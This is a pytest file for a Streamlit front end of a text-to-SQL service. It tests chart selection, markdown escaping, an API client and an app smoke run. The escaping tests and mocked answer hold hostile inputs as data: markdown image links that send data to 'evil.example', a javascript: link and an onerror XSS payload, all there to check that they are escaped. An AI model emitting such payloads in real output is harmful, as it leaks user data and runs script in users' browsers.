"""Streamlit UI: chart choice, escaping, API client, and a smoke run of the app."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest

from querycraft.ui.charts import choose_chart
from querycraft.ui.client import ApiError, QueryCraftClient
from querycraft.ui.format import fmt_cost, fmt_number, md_escape

APP = Path(__file__).resolve().parent.parent / "src" / "querycraft" / "ui" / "streamlit_app.py"


# ------------------------------------------------------------------ charts
@pytest.mark.parametrize(
    ("columns", "rows", "kind"),
    [
        (["orders"], [[99441]], "number"),
        (["month", "orders"], [["2017-01-01", 800], ["2017-02-01", 1780]], "line"),
        (["month", "orders"], [["2017-01", 800], ["2017-02", 1780]], "line"),
        (["state", "customers"], [["SP", 40302], ["RJ", 12384]], "bar"),
        (["weekday", "late_pct"], [[1, 7.4], [2, 7.0], [3, 6.9]], "column"),
        (["year", "revenue"], [[2017, 1.0], [2018, 2.0]], "column"),
        (["a", "b"], [[1.5, 2.0], [2.5, 3.0]], "none"),  # no labels, not codes
        (["state"], [["SP"], ["RJ"]], "none"),  # nothing to measure
        ([], [], "none"),
    ],
)
def test_chart_follows_the_shape_of_the_result(
    columns: list[str], rows: list[list[Any]], kind: str
) -> None:
    assert choose_chart(columns, rows).kind == kind


def test_too_many_categories_fall_back_to_the_table() -> None:
    rows = [[f"city{i}", i] for i in range(31)]
    assert choose_chart(["city", "n"], rows).kind == "none"


def test_bar_lists_every_numeric_measure() -> None:
    spec = choose_chart(["seller", "revenue", "score"], [["a", 10, 4.1], ["b", 9, 4.3]])
    assert spec.kind == "bar" and spec.x == 0 and spec.measures == [1, 2]


# ------------------------------------------------------------------ escaping
@pytest.mark.parametrize(
    "hostile",
    [
        "![x](https://evil.example/leak?d=secret)",
        "[click](javascript:alert(1))",
        "<img src=x onerror=alert(1)>",
        "# Huge heading",
        "**bold** _it_ `code`",
    ],
)
def test_untrusted_text_never_becomes_markdown(hostile: str) -> None:
    out = md_escape(hostile)
    for ch in "[]()<>#*_`!":
        assert ch not in out.replace("\\" + ch, "")  # every control char is escaped


def test_formatting_helpers() -> None:
    assert md_escape(None) == ""
    assert fmt_number(40302) == "40,302"
    assert fmt_number(1003862.14) == "1.00M"
    assert fmt_number(4.5) == "4.5"
    assert fmt_number(None) == "\u2013"
    assert fmt_cost(0) == "$0" and fmt_cost(0.00061) == "$0.0006"


# ------------------------------------------------------------------ client
def _client(handler: Any) -> QueryCraftClient:
    return QueryCraftClient("http://api", "qc_k", transport=httpx.MockTransport(handler))


def test_client_sends_the_key_and_returns_the_answer() -> None:
    seen: dict[str, Any] = {}

    def handler(req: httpx.Request) -> httpx.Response:
        seen["auth"] = req.headers["authorization"]
        return httpx.Response(200, json={"status": "answered", "answer": "42"})

    assert _client(handler).ask("q?", session_id="s")["answer"] == "42"
    assert seen["auth"] == "Bearer qc_k"


@pytest.mark.parametrize(
    ("status", "headers", "needle"),
    [
        (401, {}, "API key"),
        (429, {"retry-after": "12"}, "12 s"),
        (502, {}, "provider"),
        (503, {}, "budget"),
    ],
)
def test_client_turns_errors_into_friendly_messages(
    status: int, headers: dict[str, str], needle: str
) -> None:
    detail = "the service's LLM budget is used up" if status == 503 else "limit"
    resp = httpx.Response(status, json={"detail": detail}, headers=headers)
    with pytest.raises(ApiError, match=needle) as e:
        _client(lambda req: resp).ask("q?")
    assert e.value.status == status


def test_client_health_never_raises() -> None:
    def down(req: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("refused")

    assert _client(down).health()["status"] == "unreachable"
    with pytest.raises(ApiError, match="reach"):
        _client(down).ask("q?")


# ------------------------------------------------------------------ app smoke test
ANSWER = {
    "query_id": "11111111-2222-3333-4444-555555555555",
    "status": "answered",
    "answer": "SP leads with 40,302 customers. ![x](https://evil.example/p)",
    "sql": "SELECT customer_state, COUNT(*) FROM customers GROUP BY 1",
    "columns": ["state", "customers"],
    "rows": [["SP", 40302], ["RJ", 12384]],
    "row_count": 2,
    "assumptions": ["Customers counted by unique id."],
    "cached": False,
    "cost_usd": 0.0004,
    "latency_ms": 4100.0,
}


def test_app_renders_and_answers_with_a_mocked_api(monkeypatch: pytest.MonkeyPatch) -> None:
    from streamlit.testing.v1 import AppTest

    monkeypatch.setenv("QUERYCRAFT_API_KEY", "qc_demo")
    monkeypatch.setattr(QueryCraftClient, "health", lambda self: {"status": "ready"})

    def ask_stream(self: Any, q: str, session_id: str | None = None) -> Any:
        yield "status", {"step": "drafting_sql"}
        yield "status", {"step": "running_sql"}
        yield "result", {k: ANSWER[k] for k in ("sql", "columns", "rows")}
        yield "status", {"step": "explaining"}
        yield "answer_delta", {"text": "Partial "}
        yield "answer_restart", {}  # the provider failed over mid-answer
        yield "answer_delta", {"text": ANSWER["answer"]}
        yield "done", ANSWER

    monkeypatch.setattr(QueryCraftClient, "ask_stream", ask_stream)

    at = AppTest.from_file(str(APP), default_timeout=30).run()
    assert not at.exception
    assert any("Ask your e-commerce data anything" in m.value for m in at.markdown)

    at.chat_input[0].set_value("Which states have the most customers?").run()
    assert not at.exception
    texts = " ".join(m.value for m in at.markdown)
    assert "SP leads with 40,302 customers" in texts
    assert "![x](https" not in texts  # the injected image link was escaped
    assert len(at.tabs) == 3  # chart, table, SQL
    assert at.session_state["messages"][-1]["data"]["query_id"] == ANSWER["query_id"]
    assert "Partial" not in texts  # the rerun shows the final answer, not the stream


def test_feedback_reports_cache_eviction() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        rating = json.loads(request.content)["rating"]
        if rating == 0:
            return httpx.Response(404, json={"detail": "no such question"})
        return httpx.Response(201, json={"status": "recorded", "cache_evicted": rating == -1})

    c = QueryCraftClient("http://api", "qc_x", transport=httpx.MockTransport(handler))
    assert c.feedback("q", -1) == "evicted"
    assert c.feedback("q", 1) == "recorded"
    assert c.feedback("q", 0) == "failed"
